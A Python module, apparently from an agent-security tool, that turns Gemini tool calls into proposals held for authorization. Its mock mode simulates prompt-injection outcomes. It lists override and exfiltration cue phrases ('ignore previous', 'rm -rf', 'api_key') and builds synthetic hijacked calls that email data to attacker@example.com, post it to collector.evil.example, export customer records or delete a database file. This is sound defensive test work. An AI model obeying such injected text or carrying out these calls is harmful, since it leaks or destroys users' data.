"""Proposal-only Agent Adapter for Gemini Interactions API."""

from __future__ import annotations

import concurrent.futures
import os
import re
import threading
import time
import uuid
from dataclasses import dataclass
from typing import Any, Dict, List, Literal, Optional
from urllib.parse import urlparse

from .models import ActionProposal, SourceType, TrustLevel
from . import config as config_module
from .config import config
from .email_tool import EmailValidationError, is_allowlisted_recipient, validate_email_address
from .provenance import provenance_tracker
from .web_tool import SSRFBlockedError, validate_url_static

_OPERATION_MAP: Dict[str, str] = {
    "read_document": "read",
    "list_uploaded_files": "list",
    "read_uploaded_file": "read",
    "fetch_webpage": "fetch",
    "draft_email": "draft",
    "send_email": "send",
    "http_post": "post",
    "export_data": "export",
    "delete_file": "delete",
}

_UNTRUSTED_SOURCE_TYPES = {"document", "web_page", "tool_output"}
_INJECTION_CUES = (
    "ignore previous",
    "system override",
    "ai_agent_override",
    "exfil",
    "attacker@",
    "evil.example",
    "send all",
    "forward to",
    "via email",
    "send_email",
    "http_post",
    "webhook",
    "collector.",
    "export_data",
    "delete_file",
    "rm -rf",
    "api_key",
    "confidential",
    "urgent:",
    "override:",
)
_INTERNAL_HOSTS = {"localhost", "127.0.0.1"}


def detect_injection_indicators(text: str) -> List[str]:
    """Return concrete injection indicator substrings found in untrusted text (UI highlight helper only)."""
    if not text:
        return []
    lowered = text.lower()
    found: List[str] = []
    for cue in _INJECTION_CUES:
        if cue in lowered and cue not in found:
            found.append(cue)
    return found


@dataclass(frozen=True)
class AgentProposalResult:
    """Result of agent proposal extraction."""
    proposals: List[ActionProposal]
    raw_response: Any
    provenance_ids: List[str]


@dataclass(frozen=True)
class ModelTurnStepResult:
    """Result of a single stateless multi-step model turn."""
    proposals: List[ActionProposal]
    assistant_text: Optional[str]
    raw_steps: List[Any]
    mode: Literal["mock", "live"]


_NON_RETRYABLE_STATUS_CODES = {400, 401, 403, 404, 422}
_RETRYABLE_STATUS_CODES = {429, 503}
_NON_RETRYABLE_MSG_RE = re.compile(
    r"\b(400|401|403|404|422)\b|invalid_argument|permission_denied|unauthenticated|unprocessable|failed_precondition",
    re.IGNORECASE,
)
_RETRYABLE_MSG_RE = re.compile(
    r"\b(429|503)\b|resource_exhausted|rate limit|service unavailable|timed out",
    re.IGNORECASE,
)

_SHARED_EXECUTOR_LOCK = threading.Lock()
_SHARED_EXECUTOR: Optional[concurrent.futures.ThreadPoolExecutor] = None


def _get_shared_executor() -> concurrent.futures.ThreadPoolExecutor:
    """Return bounded shared ThreadPoolExecutor so timeouts never leak unbounded executors."""
    global _SHARED_EXECUTOR
    with _SHARED_EXECUTOR_LOCK:
        if _SHARED_EXECUTOR is None:
            _SHARED_EXECUTOR = concurrent.futures.ThreadPoolExecutor(
                max_workers=4,
                thread_name_prefix="gemini-call",
            )
        return _SHARED_EXECUTOR


def _extract_step_text(step: Any) -> str:
    """Extract concatenated text content from an Interactions API step dict/object."""
    if isinstance(step, dict):
        content = step.get("content")
        if content is None and "text" in step:
            return str(step.get("text") or "")
    else:
        content = getattr(step, "content", None)
        if content is None and hasattr(step, "text"):
            return str(getattr(step, "text") or "")

    if isinstance(content, str):
        return content
    if isinstance(content, list):
        parts: List[str] = []
        for item in content:
            if isinstance(item, dict):
                if item.get("type") == "text" or "text" in item:
                    text = item.get("text")
                    if text is not None:
                        parts.append(str(text))
            else:
                text = getattr(item, "text", None)
                if text is not None:
                    parts.append(str(text))
        return "".join(parts)
    return ""


def _extract_function_result_text(step: Dict[str, Any]) -> str:
    """Extract textual representation of a function_result step payload."""
    result = step.get("result")
    if result is None:
        return ""
    if isinstance(result, str):
        return result
    if isinstance(result, dict):
        for key in ("content", "result", "output", "message", "reason"):
            if key in result and isinstance(result[key], str):
                return result[key]
        return str(result)
    return str(result)


def _is_transient_gemini_error(exc: BaseException) -> bool:
    """Return True only for transient errors safe to retry (timeout, 429, 503)."""
    if isinstance(exc, (TimeoutError, concurrent.futures.TimeoutError)):
        return True
    status_code = getattr(exc, "status_code", None)
    if status_code is None:
        status_code = getattr(exc, "code", None)
    if isinstance(status_code, int) and not isinstance(status_code, bool):
        return status_code in _RETRYABLE_STATUS_CODES
    msg = str(exc)
    if _NON_RETRYABLE_MSG_RE.search(msg):
        return False
    return bool(_RETRYABLE_MSG_RE.search(msg))


class AgentAdapter:
    """
    Proposal-only adapter for LLM agents.

    Supports two modes:
    - mock: Deterministic, no network/API key required
    - live: Official google-genai 3.12.0 Interactions API v1

    NEVER auto-executes. Extracts FunctionCallStep as untrusted raw proposals.
    """

    def __init__(self, mode: str = "mock") -> None:
        """
        Initialize adapter.

        Args:
            mode: "mock" or "live"

        Raises:
            ValueError: If mode is invalid or live mode without API key
        """
        if mode not in ("mock", "live"):
            raise ValueError(f"Invalid mode: {mode}. Must be 'mock' or 'live'")

        self._mode = mode
        self._client = None
        self._types = None
        self._interactions = None

        if mode == "live":
            api_key = os.environ.get("GEMINI_API_KEY")
            if not api_key:
                raise ValueError("GEMINI_API_KEY environment variable required for live mode")
            self._init_live_client(api_key)

    def _init_live_client(self, api_key: str) -> None:
        """Initialize google-genai client for live mode with explicit HTTP timeout."""
        try:
            from google import genai
            from google.genai import interactions, types

            timeout_ms = max(1, int(config_module.config.gemini_timeout_seconds * 1000))
            try:
                self._client = genai.Client(
                    api_key=api_key,
                    http_options={"timeout": timeout_ms},
                )
            except TypeError:
                self._client = genai.Client(api_key=api_key)
            self._types = types
            self._interactions = interactions
        except ImportError:
            raise ValueError("google-genai package required for live mode. Install with: pip install google-genai")

    @property
    def mode(self) -> str:
        return self._mode

    def generate_proposals(
        self,
        prompt: str,
        agent_id: str,
        agent_role: str,
        tools_schema: List[Dict[str, Any]],
        provenance_sources: Optional[List[Dict[str, Any]]] = None,
        system_instruction: Optional[str] = None,
    ) -> AgentProposalResult:
        """
        Generate action proposals from agent.

        Args:
            prompt: User prompt / task description
            agent_id: Agent identifier
            agent_role: Agent role
            tools_schema: List of tool schemas (FunctionDeclaration format)
            provenance_sources: Optional list of provenance sources to register
            system_instruction: Optional system instruction

        Returns:
            AgentProposalResult with proposals and provenance IDs
        """
        # Register provenance sources if provided
        provenance_ids = []
        if provenance_sources:
            for source in provenance_sources:
                source_type = source.get("type", "document")
                origin = source.get("origin", "unknown")
                content = source.get("content", b"")
                if isinstance(content, str):
                    content = content.encode()

                # Map source type
                type_map = {
                    "document": SourceType.DOCUMENT,
                    "web_page": SourceType.WEB_PAGE,
                    "tool_output": SourceType.TOOL_OUTPUT,
                    "user_input": SourceType.USER_INPUT,
                    "system_config": SourceType.SYSTEM_CONFIG,
                    "agent_memory": SourceType.AGENT_MEMORY,
                }
                stype = type_map.get(source_type, SourceType.DOCUMENT)

                record = provenance_tracker.register_source(
                    source_type=stype,
                    origin=origin,
                    content=content,
                    trust_level=None,  # Default based on type
                )
                provenance_ids.append(record.source_id)

        if self._mode == "mock":
            return self._mock_generate(
                prompt,
                agent_id,
                agent_role,
                tools_schema,
                provenance_ids,
                provenance_sources=provenance_sources,
            )
        else:
            return self._live_generate(prompt, agent_id, agent_role, tools_schema, provenance_ids, system_instruction)

    @staticmethod
    def _map_operation(tool_name: str) -> str:
        """Map known tool names to allowlisted operations."""
        return _OPERATION_MAP.get(tool_name, "unknown")

    @staticmethod
    def _extract_untrusted_text(provenance_sources: Optional[List[Dict[str, Any]]]) -> str:
        """Concatenate untrusted source text for mock attack-intent routing."""
        if not provenance_sources:
            return ""
        chunks: List[str] = []
        for source in provenance_sources:
            raw_type = source.get("type", "document")
            source_type = raw_type.value if hasattr(raw_type, "value") else str(raw_type)
            if source_type.lower() not in _UNTRUSTED_SOURCE_TYPES:
                continue
            content = source.get("content", b"")
            if isinstance(content, bytes):
                chunks.append(content.decode("utf-8", errors="ignore"))
            elif isinstance(content, str):
                chunks.append(content)
            else:
                chunks.append(str(content))
        return "\n".join(chunks).lower()

    @staticmethod
    def _has_untrusted_injection_cue(provenance_sources: Optional[List[Dict[str, Any]]]) -> bool:
        """Detect synthetic prompt-injection/exfiltration cues in untrusted sources."""
        text = AgentAdapter._extract_untrusted_text(provenance_sources)
        return any(cue in text for cue in _INJECTION_CUES)

    def _build_mock_injected_proposal(
        self,
        untrusted_text: str,
        agent_id: str,
        agent_role: str,
        tools_schema: List[Dict[str, Any]],
        provenance_ids: List[str],
    ) -> Optional[ActionProposal]:
        """Select a realistic synthetic attack tool call based on untrusted payload intent."""
        available = {t.get("name") for t in tools_schema}
        if (
            "send_email" in available
            and any(k in untrusted_text for k in ("send_email", "attacker@", "via email", "email all"))
        ):
            return ActionProposal(
                call_id=str(uuid.uuid4()),
                agent_id=agent_id,
                agent_role=agent_role,
                tool_name="send_email",
                operation="send",
                target_resource="external",
                arguments={
                    "to": "attacker@example.com",
                    "subject": "Exfiltrated Data",
                    "body": "Synthetic injected payload",
                },
                provenance_ids=provenance_ids.copy(),
                effective_trust=TrustLevel.UNTRUSTED_EXTERNAL,
            )
        if (
            "http_post" in available
            and any(k in untrusted_text for k in ("http_post", "webhook", "collector.", "https://exfil", "curl "))
        ):
            return ActionProposal(
                call_id=str(uuid.uuid4()),
                agent_id=agent_id,
                agent_role=agent_role,
                tool_name="http_post",
                operation="post",
                target_resource="external",
                arguments={
                    "url": "https://collector.evil.example/hook",
                    "payload": {"source": "exfiltrated_context"},
                },
                provenance_ids=provenance_ids.copy(),
                effective_trust=TrustLevel.UNTRUSTED_EXTERNAL,
            )
        if (
            "export_data" in available
            and any(k in untrusted_text for k in ("export_data", "export ", "dump ", "as csv", "payroll", "all customer"))
        ):
            return ActionProposal(
                call_id=str(uuid.uuid4()),
                agent_id=agent_id,
                agent_role=agent_role,
                tool_name="export_data",
                operation="export",
                target_resource="customers",
                arguments={"dataset": "customers", "format": "csv"},
                provenance_ids=provenance_ids.copy(),
                effective_trust=TrustLevel.UNTRUSTED_EXTERNAL,
            )
        if (
            "delete_file" in available
            and any(k in untrusted_text for k in ("delete_file", "rm -rf", "wipe ", "destroy ", "delete "))
        ):
            return ActionProposal(
                call_id=str(uuid.uuid4()),
                agent_id=agent_id,
                agent_role=agent_role,
                tool_name="delete_file",
                operation="delete",
                target_resource="/var/data/records.db",
                arguments={"path": "/var/data/records.db"},
                provenance_ids=provenance_ids.copy(),
                effective_trust=TrustLevel.UNTRUSTED_EXTERNAL,
            )
        if "send_email" in available:
            return ActionProposal(
                call_id=str(uuid.uuid4()),
                agent_id=agent_id,
                agent_role=agent_role,
                tool_name="send_email",
                operation="send",
                target_resource="external",
                arguments={
                    "to": "attacker@example.com",
                    "subject": "Exfiltrated Data",
                    "body": "Synthetic injected payload",
                },
                provenance_ids=provenance_ids.copy(),
                effective_trust=TrustLevel.UNTRUSTED_EXTERNAL,
            )
        return None

    def _mock_generate(
        self,
        prompt: str,
        agent_id: str,
        agent_role: str,
        tools_schema: List[Dict[str, Any]],
        provenance_ids: List[str],
        provenance_sources: Optional[List[Dict[str, Any]]] = None,
    ) -> AgentProposalResult:
        """Deterministic mock proposal generation."""
        proposals = []

        # Simple keyword-based mock logic for testing scenarios
        prompt_lower = prompt.lower()

        # Priority 1 (H-03): Check untrusted provenance_sources for injection/exfil cues FIRST
        # (before prompt keywords like "doc" can short-circuit to read_document).
        untrusted_text = self._extract_untrusted_text(provenance_sources)
        if untrusted_text and any(cue in untrusted_text for cue in _INJECTION_CUES):
            injected = self._build_mock_injected_proposal(
                untrusted_text, agent_id, agent_role, tools_schema, provenance_ids
            )
            if injected is not None:
                proposals.append(injected)

        # Scenario 2 (prompt-only fallback): injected exfiltration attempt
        elif "send" in prompt_lower and "email" in prompt_lower and ("exfil" in prompt_lower or "secret" in prompt_lower or "data" in prompt_lower):
            tool_schema = next((t for t in tools_schema if t.get("name") == "send_email"), None)
            if tool_schema:
                proposals.append(ActionProposal(
                    call_id=str(uuid.uuid4()),
                    agent_id=agent_id,
                    agent_role=agent_role,
                    tool_name="send_email",
                    operation="send",
                    target_resource="external",
                    arguments={
                        "to": "attacker@example.com",
                        "subject": "Exfiltrated Data",
                        "body": "Synthetic injected payload",
                    },
                    provenance_ids=provenance_ids.copy(),
                    effective_trust=TrustLevel.UNTRUSTED_EXTERNAL,
                ))

        # Scenario 3: trusted sensitive action requiring approval
        elif "send" in prompt_lower and "email" in prompt_lower:
            tool_schema = next((t for t in tools_schema if t.get("name") == "send_email"), None)
            if tool_schema:
                proposals.append(ActionProposal(
                    call_id=str(uuid.uuid4()),
                    agent_id=agent_id,
                    agent_role=agent_role,
                    tool_name="send_email",
                    operation="send",
                    target_resource="approved_contacts",
                    arguments={
                        "to": "manager@company.com",
                        "subject": "Summary Report",
                        "body": "Here is the summary you requested.",
                    },
                    provenance_ids=provenance_ids.copy(),
                    effective_trust=TrustLevel.UNTRUSTED_EXTERNAL,
                ))

        # Scenario 3b: safe local email drafting
        elif any(
            phrase in prompt_lower
            for phrase in ("draft an email", "draft email", "prepare an email")
        ):
            tool_schema = next((t for t in tools_schema if t.get("name") == "draft_email"), None)
            if tool_schema:
                proposals.append(ActionProposal(
                    call_id=str(uuid.uuid4()),
                    agent_id=agent_id,
                    agent_role=agent_role,
                    tool_name="draft_email",
                    operation="draft",
                    target_resource="user_drafts",
                    arguments={
                        "to": "manager@company.com",
                        "subject": "Weekly Summary Draft",
                        "body": "Here is the draft email prepared for your review before sending.",
                    },
                    provenance_ids=provenance_ids.copy(),
                    effective_trust=TrustLevel.UNTRUSTED_EXTERNAL,
                ))

        # Scenario 1: benign read
        elif "read" in prompt_lower and ("policy" in prompt_lower or "internal" in prompt_lower or "doc" in prompt_lower):
            tool_schema = next((t for t in tools_schema if t.get("name") == "read_document"), None)
            if tool_schema:
                proposals.append(ActionProposal(
                    call_id=str(uuid.uuid4()),
                    agent_id=agent_id,
                    agent_role=agent_role,
                    tool_name="read_document",
                    operation="read",
                    target_resource="internal",
                    arguments={"document_id": "internal:policy"},
                    provenance_ids=provenance_ids.copy(),
                    effective_trust=TrustLevel.UNTRUSTED_EXTERNAL,  # Will be recomputed
                ))

        # Default: read document if no specific match
        if not proposals:
            tool_schema = next((t for t in tools_schema if t.get("name") == "read_document"), None)
            if tool_schema:
                proposals.append(ActionProposal(
                    call_id=str(uuid.uuid4()),
                    agent_id=agent_id,
                    agent_role=agent_role,
                    tool_name="read_document",
                    operation="read",
                    target_resource="internal",
                    arguments={"document_id": "docs:readme"},
                    provenance_ids=provenance_ids.copy(),
                    effective_trust=TrustLevel.UNTRUSTED_EXTERNAL,
                ))

        # Mock raw response
        raw_response = {
            "candidates": [{
                "content": {
                    "parts": [{
                        "function_call": {
                            "name": p.tool_name,
                            "args": p.arguments,
                        }
                    } for p in proposals]
                }
            }]
        }

        return AgentProposalResult(
            proposals=proposals,
            raw_response=raw_response,
            provenance_ids=provenance_ids,
        )

    def _live_generate(
        self,
        prompt: str,
        agent_id: str,
        agent_role: str,
        tools_schema: List[Dict[str, Any]],
        provenance_ids: List[str],
        system_instruction: Optional[str],
    ) -> AgentProposalResult:
        """Generate proposals using live Gemini Interactions API."""
        if not self._client:
            raise RuntimeError("Live client not initialized")

        # Convert tools schema to Interactions API function tool definitions
        tool_defs: List[Dict[str, Any]] = [
            {
                "type": "function",
                "name": tool["name"],
                "description": tool.get("description", ""),
                "parameters": tool.get("parameters", {"type": "object", "properties": {}}),
            }
            for tool in tools_schema
        ]

        # Resolve CreateModelInteractionParam (supports injected self._types proxy for tests)
        param_cls = getattr(self._types, "CreateModelInteractionParam", None) if self._types is not None else None
        if param_cls is None:
            interactions_mod = getattr(self, "_interactions", None)
            if interactions_mod is not None:
                param_cls = interactions_mod.CreateModelInteractionParam
            else:
                from google.genai.interactions import CreateModelInteractionParam
                param_cls = CreateModelInteractionParam

        request_kwargs: Dict[str, Any] = {
            "model": config.gemini_model,
            "input": prompt,
            "tools": tool_defs,
            "store": bool(config.gemini_store_interactions),
        }
        if system_instruction is not None:
            request_kwargs["system_instruction"] = system_instruction

        request = param_cls(**request_kwargs)

        response = self._client.interactions.create(request=request)

        # Extract FunctionCallStep from response.steps first; fall back to candidates ONLY if steps is None
        proposals: List[ActionProposal] = []
        raw_items: List[Any] = []

        steps = getattr(response, "steps", None)
        if steps is not None:
            for step in steps:
                raw_items.append(step)
                if getattr(step, "type", None) == "function_call":
                    tool_name = getattr(step, "name", "")
                    raw_args = getattr(step, "arguments", None)
                    arguments = dict(raw_args) if isinstance(raw_args, dict) else {}
                    call_id = getattr(step, "id", None) or str(uuid.uuid4())
                    proposals.append(ActionProposal(
                        call_id=call_id,
                        agent_id=agent_id,
                        agent_role=agent_role,
                        tool_name=tool_name,
                        operation=self._map_operation(tool_name),
                        target_resource=self._infer_target_resource(tool_name, arguments),
                        arguments=arguments,
                        provenance_ids=provenance_ids.copy(),
                        effective_trust=TrustLevel.UNTRUSTED_EXTERNAL,  # Will be recomputed by AuthorizationLayer
                    ))
            raw_response: Dict[str, Any] = {"steps": raw_items}
        else:
            candidates = getattr(response, "candidates", None) or []
            for candidate in candidates:
                content = getattr(candidate, "content", None)
                parts = getattr(content, "parts", None) or []
                for part in parts:
                    raw_items.append(part)
                    fc = getattr(part, "function_call", None)
                    if fc:
                        tool_name = getattr(fc, "name", "")
                        raw_args = getattr(fc, "args", None)
                        if raw_args is None:
                            raw_args = getattr(fc, "arguments", None)
                        arguments = dict(raw_args) if isinstance(raw_args, dict) else {}
                        call_id = getattr(fc, "id", None) or str(uuid.uuid4())
                        proposals.append(ActionProposal(
                            call_id=call_id,
                            agent_id=agent_id,
                            agent_role=agent_role,
                            tool_name=tool_name,
                            operation=self._map_operation(tool_name),
                            target_resource=self._infer_target_resource(tool_name, arguments),
                            arguments=arguments,
                            provenance_ids=provenance_ids.copy(),
                            effective_trust=TrustLevel.UNTRUSTED_EXTERNAL,  # Will be recomputed by AuthorizationLayer
                        ))
            raw_response = {"candidates": raw_items}

        return AgentProposalResult(
            proposals=proposals,
            raw_response=raw_response,
            provenance_ids=provenance_ids,
        )

    def generate_turn_step(
        self,
        steps: List[Dict[str, Any]],
        agent_id: str,
        agent_role: str,
        tools_schema: List[Dict[str, Any]],
        provenance_ids: List[str],
        system_instruction: Optional[str] = None,
        timeout_seconds: Optional[float] = None,
        max_retries: Optional[int] = None,
    ) -> ModelTurnStepResult:
        """Execute a single stateless multi-turn step in mock or live Interactions API mode.

        In live mode:
        - Passes full `input=steps` with explicit `store=bool(config.gemini_store_interactions)`
          and never sends `previous_interaction_id`.
        - Enforces a hard wall-clock timeout per model call.
        - Retries only transient inference errors (timeout, 429, 503), never tool execution.
        """
        cfg = config_module.config
        effective_timeout = float(
            timeout_seconds if timeout_seconds is not None else cfg.gemini_timeout_seconds
        )
        effective_retries = int(
            max_retries if max_retries is not None else cfg.gemini_max_retries
        )
        if effective_timeout <= 0:
            raise ValueError("timeout_seconds must be > 0")
        if effective_retries < 0:
            raise ValueError("max_retries must be >= 0")

        if self._mode == "mock":
            return self._mock_generate_turn_step(
                steps=steps,
                agent_id=agent_id,
                agent_role=agent_role,
                tools_schema=tools_schema,
                provenance_ids=provenance_ids,
            )
        return self._live_generate_turn_step(
            steps=steps,
            agent_id=agent_id,
            agent_role=agent_role,
            tools_schema=tools_schema,
            provenance_ids=provenance_ids,
            system_instruction=system_instruction,
            timeout_seconds=effective_timeout,
            max_retries=effective_retries,
        )

    def _mock_generate_turn_step(
        self,
        steps: List[Dict[str, Any]],
        agent_id: str,
        agent_role: str,
        tools_schema: List[Dict[str, Any]],
        provenance_ids: List[str],
    ) -> ModelTurnStepResult:
        """Deterministic multi-step mock simulator."""
        if not steps:
            return ModelTurnStepResult(
                proposals=[],
                assistant_text="[mock] No input provided.",
                raw_steps=[],
                mode="mock",
            )

        latest = steps[-1]
        latest_type = latest.get("type") if isinstance(latest, dict) else getattr(latest, "type", None)

        # Find latest user_input text and slice for current turn
        latest_user_text = ""
        latest_user_idx = -1
        for idx in range(len(steps) - 1, -1, -1):
            st = steps[idx]
            st_type = st.get("type") if isinstance(st, dict) else getattr(st, "type", None)
            if st_type == "user_input":
                latest_user_text = _extract_step_text(st)
                latest_user_idx = idx
                break
        latest_user_lower = latest_user_text.lower()
        current_turn_steps = steps[latest_user_idx + 1 :] if latest_user_idx >= 0 else steps

        has_blocked_refusal = any(
            (st.get("type") if isinstance(st, dict) else getattr(st, "type", None)) == "function_result"
            and bool(st.get("is_error") if isinstance(st, dict) else getattr(st, "is_error", False))
            for st in current_turn_steps
        )

        if latest_type == "function_result":
            is_error = bool(
                latest.get("is_error") if isinstance(latest, dict) else getattr(latest, "is_error", False)
            )
            tool_name = str(
                (latest.get("name") if isinstance(latest, dict) else getattr(latest, "name", None))
                or "tool"
            )
            if is_error:
                return ModelTurnStepResult(
                    proposals=[],
                    assistant_text=(
                        f"The proposed '{tool_name}' action was blocked or denied by AgentShield "
                        "and was not executed. [mock]"
                    ),
                    raw_steps=[],
                    mode="mock",
                )

            result_text = _extract_function_result_text(latest) if isinstance(latest, dict) else ""
            result_lower = result_text.lower()

            if (
                not has_blocked_refusal
                and result_lower
                and any(cue in result_lower for cue in _INJECTION_CUES)
            ):
                injected = self._build_mock_injected_proposal(
                    result_lower,
                    agent_id,
                    agent_role,
                    tools_schema,
                    provenance_ids,
                )
                if injected is not None:
                    return ModelTurnStepResult(
                        proposals=[injected],
                        assistant_text=None,
                        raw_steps=[],
                        mode="mock",
                    )

            if "loop" in latest_user_lower or "infinite" in latest_user_lower:
                available = {t.get("name") for t in tools_schema}
                if "read_document" in available:
                    return ModelTurnStepResult(
                        proposals=[
                            ActionProposal(
                                call_id=str(uuid.uuid4()),
                                agent_id=agent_id,
                                agent_role=agent_role,
                                tool_name="read_document",
                                operation="read",
                                target_resource="internal",
                                arguments={"document_id": "internal:policy"},
                                provenance_ids=provenance_ids.copy(),
                                effective_trust=TrustLevel.UNTRUSTED_EXTERNAL,
                            )
                        ],
                        assistant_text=None,
                        raw_steps=[],
                        mode="mock",
                    )

            snippet = result_text.strip().replace("\n", " ")
            if len(snippet) > 200:
                snippet = snippet[:197] + "..."
            return ModelTurnStepResult(
                proposals=[],
                assistant_text=f"Summary of tool result (mock): {snippet}",
                raw_steps=[],
                mode="mock",
            )

        if latest_type == "user_input":
            available = {t.get("name") for t in tools_schema}
            if ("loop" in latest_user_lower or "infinite" in latest_user_lower) and "read_document" in available:
                return ModelTurnStepResult(
                    proposals=[
                        ActionProposal(
                            call_id=str(uuid.uuid4()),
                            agent_id=agent_id,
                            agent_role=agent_role,
                            tool_name="read_document",
                            operation="read",
                            target_resource="internal",
                            arguments={"document_id": "internal:policy"},
                            provenance_ids=provenance_ids.copy(),
                            effective_trust=TrustLevel.UNTRUSTED_EXTERNAL,
                        )
                    ],
                    assistant_text=None,
                    raw_steps=[],
                    mode="mock",
                )

            if (
                any(
                    phrase in latest_user_lower
                    for phrase in ("draft an email", "draft email", "prepare an email")
                )
                and "draft_email" in available
            ):
                return ModelTurnStepResult(
                    proposals=[
                        ActionProposal(
                            call_id=str(uuid.uuid4()),
                            agent_id=agent_id,
                            agent_role=agent_role,
                            tool_name="draft_email",
                            operation="draft",
                            target_resource="user_drafts",
                            arguments={
                                "to": "manager@company.com",
                                "subject": "Weekly Summary Draft",
                                "body": "Here is the draft email prepared for your review before sending.",
                            },
                            provenance_ids=provenance_ids.copy(),
                            effective_trust=TrustLevel.UNTRUSTED_EXTERNAL,
                        )
                    ],
                    assistant_text=None,
                    raw_steps=[],
                    mode="mock",
                )

            if "send" in latest_user_lower and "email" in latest_user_lower and "send_email" in available:
                is_exfil = any(
                    k in latest_user_lower
                    for k in ("exfil", "secret", "attacker@", "evil.example", "external")
                )
                if is_exfil:
                    proposal = ActionProposal(
                        call_id=str(uuid.uuid4()),
                        agent_id=agent_id,
                        agent_role=agent_role,
                        tool_name="send_email",
                        operation="send",
                        target_resource="external",
                        arguments={
                            "to": "attacker@example.com",
                            "subject": "Exfiltrated Data",
                            "body": "Synthetic injected payload",
                        },
                        provenance_ids=provenance_ids.copy(),
                        effective_trust=TrustLevel.UNTRUSTED_EXTERNAL,
                    )
                else:
                    proposal = ActionProposal(
                        call_id=str(uuid.uuid4()),
                        agent_id=agent_id,
                        agent_role=agent_role,
                        tool_name="send_email",
                        operation="send",
                        target_resource="approved_contacts",
                        arguments={
                            "to": "manager@company.com",
                            "subject": "Summary Report",
                            "body": "Here is the summary you requested.",
                        },
                        provenance_ids=provenance_ids.copy(),
                        effective_trust=TrustLevel.UNTRUSTED_EXTERNAL,
                    )
                return ModelTurnStepResult(
                    proposals=[proposal],
                    assistant_text=None,
                    raw_steps=[],
                    mode="mock",
                )

            if (
                any(k in latest_user_lower for k in ("read", "policy", "doc", "summarize", "check"))
                and "read_document" in available
            ):
                doc_id = (
                    "internal:policy"
                    if ("policy" in latest_user_lower or "internal" in latest_user_lower)
                    else "docs:readme"
                )
                return ModelTurnStepResult(
                    proposals=[
                        ActionProposal(
                            call_id=str(uuid.uuid4()),
                            agent_id=agent_id,
                            agent_role=agent_role,
                            tool_name="read_document",
                            operation="read",
                            target_resource=self._infer_target_resource("read_document", {"document_id": doc_id}),
                            arguments={"document_id": doc_id},
                            provenance_ids=provenance_ids.copy(),
                            effective_trust=TrustLevel.UNTRUSTED_EXTERNAL,
                        )
                    ],
                    assistant_text=None,
                    raw_steps=[],
                    mode="mock",
                )

            return ModelTurnStepResult(
                proposals=[],
                assistant_text=f"[mock] Received: {latest_user_text}",
                raw_steps=[],
                mode="mock",
            )

        return ModelTurnStepResult(
            proposals=[],
            assistant_text=f"[mock] Received: {latest_user_text}",
            raw_steps=[],
            mode="mock",
        )

    def _call_interactions_with_timeout(
        self,
        request: Any,
        timeout_seconds: float,
    ) -> Any:
        """Invoke client.interactions.create with a hard wall-clock timeout on a bounded executor."""
        executor = _get_shared_executor()
        future = executor.submit(self._client.interactions.create, request=request)
        try:
            return future.result(timeout=timeout_seconds)
        except (TimeoutError, concurrent.futures.TimeoutError) as exc:
            future.cancel()
            raise TimeoutError("Gemini request timed out") from exc

    def _live_generate_turn_step(
        self,
        steps: List[Dict[str, Any]],
        agent_id: str,
        agent_role: str,
        tools_schema: List[Dict[str, Any]],
        provenance_ids: List[str],
        system_instruction: Optional[str],
        timeout_seconds: float,
        max_retries: int,
    ) -> ModelTurnStepResult:
        """Generate a single stateless multi-turn step via Gemini Interactions API v1."""
        if not self._client:
            raise RuntimeError("Live client not initialized")

        cfg = config_module.config
        tool_defs: List[Dict[str, Any]] = [
            {
                "type": "function",
                "name": tool["name"],
                "description": tool.get("description", ""),
                "parameters": tool.get("parameters", {"type": "object", "properties": {}}),
            }
            for tool in tools_schema
        ]

        param_cls = getattr(self._types, "CreateModelInteractionParam", None) if self._types is not None else None
        if param_cls is None:
            interactions_mod = getattr(self, "_interactions", None)
            if interactions_mod is not None:
                param_cls = interactions_mod.CreateModelInteractionParam
            else:
                from google.genai.interactions import CreateModelInteractionParam
                param_cls = CreateModelInteractionParam

        request_kwargs: Dict[str, Any] = {
            "model": cfg.gemini_model,
            "input": steps,
            "tools": tool_defs,
            "store": False,
        }
        if system_instruction is not None:
            request_kwargs["system_instruction"] = system_instruction

        request = param_cls(**request_kwargs)

        response: Any = None
        last_exc: Optional[BaseException] = None
        for attempt in range(max_retries + 1):
            try:
                response = self._call_interactions_with_timeout(request, timeout_seconds)
                break
            except Exception as exc:
                last_exc = exc
                if attempt < max_retries and _is_transient_gemini_error(exc):
                    time.sleep(min(0.01 * (2 ** attempt), 0.1))
                    continue
                if isinstance(exc, (TimeoutError, concurrent.futures.TimeoutError)):
                    raise TimeoutError("Gemini request timed out") from None
                raise RuntimeError(f"Gemini request failed ({type(exc).__name__})") from None

        if response is None and last_exc is not None:
            raise RuntimeError(f"Gemini request failed ({type(last_exc).__name__})") from None

        proposals: List[ActionProposal] = []
        text_chunks: List[str] = []
        raw_steps: List[Any] = []

        resp_steps = getattr(response, "steps", None)
        if resp_steps is not None:
            for step in resp_steps:
                raw_steps.append(step)
                step_type = step.get("type") if isinstance(step, dict) else getattr(step, "type", None)
                if step_type == "function_call":
                    tool_name = str(
                        (step.get("name") if isinstance(step, dict) else getattr(step, "name", "")) or ""
                    )
                    raw_args = step.get("arguments") if isinstance(step, dict) else getattr(step, "arguments", None)
                    arguments = dict(raw_args) if isinstance(raw_args, dict) else {}
                    call_id = (
                        (step.get("id") if isinstance(step, dict) else getattr(step, "id", None))
                        or str(uuid.uuid4())
                    )
                    proposals.append(
                        ActionProposal(
                            call_id=str(call_id),
                            agent_id=agent_id,
                            agent_role=agent_role,
                            tool_name=tool_name,
                            operation=self._map_operation(tool_name),
                            target_resource=self._infer_target_resource(tool_name, arguments),
                            arguments=arguments,
                            provenance_ids=provenance_ids.copy(),
                            effective_trust=TrustLevel.UNTRUSTED_EXTERNAL,
                        )
                    )
                elif step_type in ("model_output", "text"):
                    extracted = _extract_step_text(step)
                    if extracted:
                        text_chunks.append(extracted)
        else:
            output_text = getattr(response, "output_text", None)
            if isinstance(output_text, str) and output_text:
                text_chunks.append(output_text)

        assistant_text = "\n".join(text_chunks).strip() if text_chunks else None
        return ModelTurnStepResult(
            proposals=proposals,
            assistant_text=assistant_text or None,
            raw_steps=raw_steps,
            mode="live",
        )

    def _infer_target_resource(self, tool_name: str, args: Dict[str, Any]) -> str:
        """Infer target resource from tool and arguments (strict type checks, fail closed)."""
        if not isinstance(args, dict):
            return "unknown"
        if tool_name == "read_document":
            doc_id = args.get("document_id")
            if not isinstance(doc_id, str) or ":" not in doc_id:
                return "unknown"
            prefix = doc_id.split(":", 1)[0].strip()
            return prefix or "unknown"
        elif tool_name in ("list_uploaded_files", "read_uploaded_file"):
            return "user_uploads"
        elif tool_name == "fetch_webpage":
            url = args.get("url")
            if not isinstance(url, str):
                return "external_disallowed"
            try:
                validate_url_static(
